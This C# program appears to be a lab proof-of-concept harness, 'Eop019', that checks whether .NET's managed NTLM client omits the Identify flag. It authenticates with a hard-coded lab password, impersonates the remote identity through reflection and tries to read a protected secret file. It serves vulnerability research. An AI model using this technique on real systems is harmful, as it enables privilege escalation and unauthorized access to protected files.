using System.Net;
using System.Net.Security;
using System.Reflection;
using System.Runtime.Loader;
using System.Security.Principal;

namespace Eop019;

internal static class Program
{
    private const uint NtlmsspNegotiateIdentify = 0x00100000;
    private static readonly string User = Env("EOP_USER", "eop019client");
    private static readonly string Password = Env("EOP_PASSWORD", "Eop019_Lab_Pass_2026!");
    private static readonly string Domain = Env("EOP_DOMAIN", Environment.MachineName);
    private static readonly string SecretFile = Env("EOP_FILE", @"C:\ProgramData\eop019\secret.txt");
    private static readonly string ForeignAssemblyPath = Env("EOP_ASM", "");
    private static readonly int Iterations = int.Parse(Env("EOP_ITERATIONS", "10"));

    public static int Main(string[] args)
    {
        AppContext.SetSwitch("System.Net.Security.UseManagedNtlm", true);

        string mode = args.Length > 0 ? args[0] : "run";
        if (mode == "client-only")
        {
            using var client = new ForeignClient(new ForeignApi(LoadForeign()), TokenImpersonationLevel.Identification);
            var (blob, status) = client.Step(null);
            var flags = blob is { Length: >= 16 } ? BitConverter.ToUInt32(blob, 12) : 0u;
            Console.WriteLine($"CLIENT_ONLY status={status} identifyFlag={((flags & NtlmsspNegotiateIdentify) != 0)} flags=0x{flags:x8} reportedLevel={client.Level}");
            return 0;
        }

        var asm = LoadForeign();
        var fk = new ForeignApi(asm);
        var arms = new[]
        {
            new Arm("managed_identification", () => new ForeignClient(fk, TokenImpersonationLevel.Identification), false),
            new Arm("managed_impersonation", () => new ForeignClient(fk, TokenImpersonationLevel.Impersonation), false),
            new Arm("managed_identification_patched_flag", () => new ForeignClient(fk, TokenImpersonationLevel.Identification), true),
            new Arm("sspi_identification", () => new NativeClient(TokenImpersonationLevel.Identification), false),
            new Arm("sspi_impersonation", () => new NativeClient(TokenImpersonationLevel.Impersonation), false),
        };

        Console.WriteLine($"ENV runner={WindowsIdentity.GetCurrent().Name} domain={Domain} user={User} file={SecretFile} asm={ForeignAssemblyPath}");
        Console.WriteLine($"ENV baseline_file_read={TryReadSecret()}");

        int failures = 0;
        foreach (var arm in arms)
        {
            var rows = new List<Row>();
            for (int i = 0; i < Iterations; i++)
            {
                Row row;
                try
                {
                    using var client = arm.Factory();
                    row = RunOne(arm.Name, i, client, arm.PatchIdentify);
                }
                catch (Exception ex)
                {
                    row = new Row(arm.Name, i, false, "", "", false, "", "", false, "EX", "", "", $"ERROR:{ex.GetType().Name}:{ex.Message}");
                    failures++;
                }
                rows.Add(row);
                Console.WriteLine(row.ToLine());
            }

            var summary = $"SUMMARY arm={arm.Name} iterations={rows.Count} " +
                          $"identifyTrue={rows.Count(r => r.Identify)} identifyFalse={rows.Count(r => !r.Identify)} " +
                          $"serverLevelIdentification={rows.Count(r => r.ServerLevel == "Identification")} " +
                          $"serverLevelImpersonation={rows.Count(r => r.ServerLevel == "Impersonation")} " +
                          $"clientLevelIdentification={rows.Count(r => r.ClientLevel == "Identification")} " +
                          $"clientLevelImpersonation={rows.Count(r => r.ClientLevel == "Impersonation")} " +
                          $"baselineDenied={rows.Count(r => r.BaselineRead.StartsWith("DENIED"))} " +
                          $"afterReadOk={rows.Count(r => r.AfterRead.StartsWith("OK"))} " +
                          $"afterReadDenied={rows.Count(r => r.AfterRead.StartsWith("DENIED"))} " +
                          $"errors={rows.Count(r => r.Error.Length > 0)}";
            Console.WriteLine(summary);
        }

        Console.WriteLine($"ENV baseline_file_read_after={TryReadSecret()}");
        Console.WriteLine($"TOTAL_ERRORS={failures}");
        return failures == 0 ? 0 : 1;
    }

    private static Row RunOne(string arm, int index, IClient client, bool patchIdentify)
    {
        var server = new NegotiateAuthentication(new NegotiateAuthenticationServerOptions
        {
            Package = "NTLM",
            Credential = CredentialCache.DefaultNetworkCredentials,
            RequiredProtectionLevel = ProtectionLevel.Sign,
        });

        byte[]? serverBlob = null;
        byte[]? type1 = null;
        string serverStatus = "None";
        string clientStatus = "None";
        bool identify = false;
        string clientLevel = client.Level;

        for (int round = 0; round < 8; round++)
        {
            var (clientBlob, cStatus) = client.Step(serverBlob);
            clientStatus = cStatus;
            if (round == 0 && clientBlob is not null)
            {
                type1 = clientBlob;
                identify = type1.Length >= 16 && (BitConverter.ToUInt32(type1, 12) & NtlmsspNegotiateIdentify) != 0;
                if (patchIdentify)
                {
                    clientBlob = (byte[])clientBlob.Clone();
                    uint flags = BitConverter.ToUInt32(clientBlob, 12) | NtlmsspNegotiateIdentify;
                    BitConverter.TryWriteBytes(clientBlob.AsSpan(12), flags);
                    identify = true;
                }
            }

            if (clientBlob is null)
            {
                serverBlob = null;
            }
            else
            {
                serverBlob = server.GetOutgoingBlob(clientBlob, out var sStatus);
                serverStatus = sStatus.ToString();
            }

            if (server.IsAuthenticated && serverStatus == "Completed")
            {
                break;
            }
            if (clientBlob is null && serverBlob is null)
            {
                break;
            }
        }

        string baseline = TryReadSecret();
        string serverLevel = server.ImpersonationLevel.ToString();
        string serverId = "";
        string afterRead = "NOT_RUN";
        string impersonatedName = "";
        string error = "";

        if (server.IsAuthenticated)
        {
            try
            {
                IIdentity remote = server.RemoteIdentity;
                serverId = remote.Name ?? "";
                if (remote is WindowsIdentity wi)
                {
                    if (serverLevel != wi.ImpersonationLevel.ToString())
                    {
                        serverLevel += "/id:" + wi.ImpersonationLevel;
                    }
                    try
                    {
                        var impersonate = typeof(WindowsIdentity).GetMethod("Impersonate", Type.EmptyTypes)
                            ?? throw new MissingMethodException("WindowsIdentity.Impersonate");
                        var context = impersonate.Invoke(wi, null);
                        try
                        {
                            impersonatedName = WindowsIdentity.GetCurrent().Name;
                            afterRead = TryReadSecret();
                        }
                        finally
                        {
                            (context as IDisposable)?.Dispose();
                        }
                    }
                    catch (Exception ex)
                    {
                        afterRead = $"EX:{ex.GetType().Name}";
                    }
                }
                else
                {
                    afterRead = $"NOT_WINDOWS_IDENTITY:{remote.GetType().Name}";
                }
            }
            catch (Exception ex)
            {
                error = $"REMOTE_EX:{ex.GetType().Name}:{ex.Message}";
            }
        }
        else
        {
            error = "SERVER_NOT_AUTHENTICATED";
        }

        bool serverAuth = server.IsAuthenticated;
        bool clientAuth = client.IsAuthenticated;
        server.Dispose();
        return new Row(arm, index, identify, clientStatus, serverStatus, serverAuth, clientLevel,
            serverLevel, clientAuth, baseline, afterRead, impersonatedName, error, type1, serverId);
    }

    private static string TryReadSecret()
    {
        try
        {
            string text = File.ReadAllText(SecretFile).Trim();
            return "OK:" + text;
        }
        catch (UnauthorizedAccessException)
        {
            return "DENIED:" + nameof(UnauthorizedAccessException);
        }
        catch (Exception ex)
        {
            return "DENIED:" + ex.GetType().Name;
        }
    }

    private static Assembly LoadForeign()
    {
        if (string.IsNullOrWhiteSpace(ForeignAssemblyPath) || !File.Exists(ForeignAssemblyPath))
        {
            throw new FileNotFoundException("EOP_ASM not found", ForeignAssemblyPath);
        }
        var alc = new AssemblyLoadContext("eop019-foreign");
        return alc.LoadFromAssemblyPath(Path.GetFullPath(ForeignAssemblyPath));
    }

    private static string Env(string name, string fallback)
        => Environment.GetEnvironmentVariable(name) is { Length: > 0 } v ? v : fallback;

    private sealed record Arm(string Name, Func<IClient> Factory, bool PatchIdentify);

    private sealed record Row(
        string Arm, int Index, bool Identify, string ClientStatus, string ServerStatus, bool ServerAuthenticated,
        string ClientLevel, string ServerLevel, bool ClientAuthenticated, string BaselineRead, string AfterRead,
        string ImpersonatedName, string Error, byte[]? Type1 = null, string ServerId = "")
    {
        public string ToLine()
        {
            string type1 = Type1 is null ? "NONE" : Convert.ToHexString(Type1);
            return $"ROW arm={Arm} iter={Index} identifyFlag={Identify} clientStatus={ClientStatus} serverStatus={ServerStatus} " +
                   $"clientLevel={ClientLevel} serverLevel={ServerLevel} serverAuth={ServerAuthenticated} clientAuth={ClientAuthenticated} " +
                   $"serverId={ServerId} baselineRead={BaselineRead} afterRead={AfterRead} impersonatedName={ImpersonatedName} " +
                   $"error={Error} type1={type1}";
        }
    }

    private interface IClient : IDisposable
    {
        string Level { get; }
        bool IsAuthenticated { get; }
        (byte[]? Blob, string Status) Step(byte[]? incoming);
    }

    private sealed class NativeClient : IClient
    {
        private readonly NegotiateAuthentication _auth;
        public NativeClient(TokenImpersonationLevel level)
        {
            _auth = new NegotiateAuthentication(new NegotiateAuthenticationClientOptions
            {
                Package = "NTLM",
                Credential = new NetworkCredential(User, Password, Domain),
                TargetName = "HTTP/" + Domain,
                RequiredProtectionLevel = ProtectionLevel.Sign,
                AllowedImpersonationLevel = level,
            });
        }
        public string Level => _auth.ImpersonationLevel.ToString();
        public bool IsAuthenticated => _auth.IsAuthenticated;
        public (byte[]? Blob, string Status) Step(byte[]? incoming)
        {
            var blob = _auth.GetOutgoingBlob(incoming.AsSpan(), out var status);
            return (blob, status.ToString());
        }
        public void Dispose() => _auth.Dispose();
    }

    private sealed class ForeignApi
    {
        public Type OptionsType { get; }
        public Type AuthType { get; }
        public Type StatusType { get; }
        public Type ProtectionType { get; }
        public MethodInfo GetBlob { get; }
        public PropertyInfo ImpersonationLevel { get; }
        public PropertyInfo IsAuthenticated { get; }
        public ConstructorInfo Ctor { get; }

        public ForeignApi(Assembly assembly)
        {
            OptionsType = assembly.GetType("System.Net.Security.NegotiateAuthenticationClientOptions", throwOnError: true)!;
            AuthType = assembly.GetType("System.Net.Security.NegotiateAuthentication", throwOnError: true)!;
            StatusType = assembly.GetType("System.Net.Security.NegotiateAuthenticationStatusCode", throwOnError: true)!;
            ProtectionType = OptionsType.GetProperty("RequiredProtectionLevel")!.PropertyType;
            GetBlob = AuthType.GetMethod("GetOutgoingBlob", new[] { typeof(string), StatusType.MakeByRefType() })
                ?? throw new MissingMethodException("GetOutgoingBlob(string, out status) not found");
            ImpersonationLevel = AuthType.GetProperty("ImpersonationLevel")!;
            IsAuthenticated = AuthType.GetProperty("IsAuthenticated")!;
            Ctor = AuthType.GetConstructor(new[] { OptionsType })!;
        }
    }

    private sealed class ForeignClient : IClient
    {
        private readonly ForeignApi _fk;
        private readonly object _auth;
        public ForeignClient(ForeignApi fk, TokenImpersonationLevel level)
        {
            _fk = fk;
            var options = Activator.CreateInstance(fk.OptionsType)!;
            Set(options, "Package", "NTLM");
            Set(options, "Credential", new NetworkCredential(User, Password, Domain));
            Set(options, "TargetName", "HTTP/" + Domain);
            Set(options, "RequiredProtectionLevel", Enum.Parse(fk.ProtectionType, "Sign"));
            Set(options, "AllowedImpersonationLevel", level);
            _auth = fk.Ctor.Invoke(new[] { options });
        }
        public string Level => _fk.ImpersonationLevel.GetValue(_auth)!.ToString()!;
        public bool IsAuthenticated => (bool)_fk.IsAuthenticated.GetValue(_auth)!;
        public (byte[]? Blob, string Status) Step(byte[]? incoming)
        {
            object?[] args = { incoming is null ? null : Convert.ToBase64String(incoming), null };
            var b64 = (string?)_fk.GetBlob.Invoke(_auth, args);
            return (b64 is null ? null : Convert.FromBase64String(b64), args[1]!.ToString()!);
        }
        private static void Set(object instance, string property, object? value)
            => instance.GetType().GetProperty(property)!.SetValue(instance, value);
        public void Dispose() => (_auth as IDisposable)?.Dispose();
    }
}
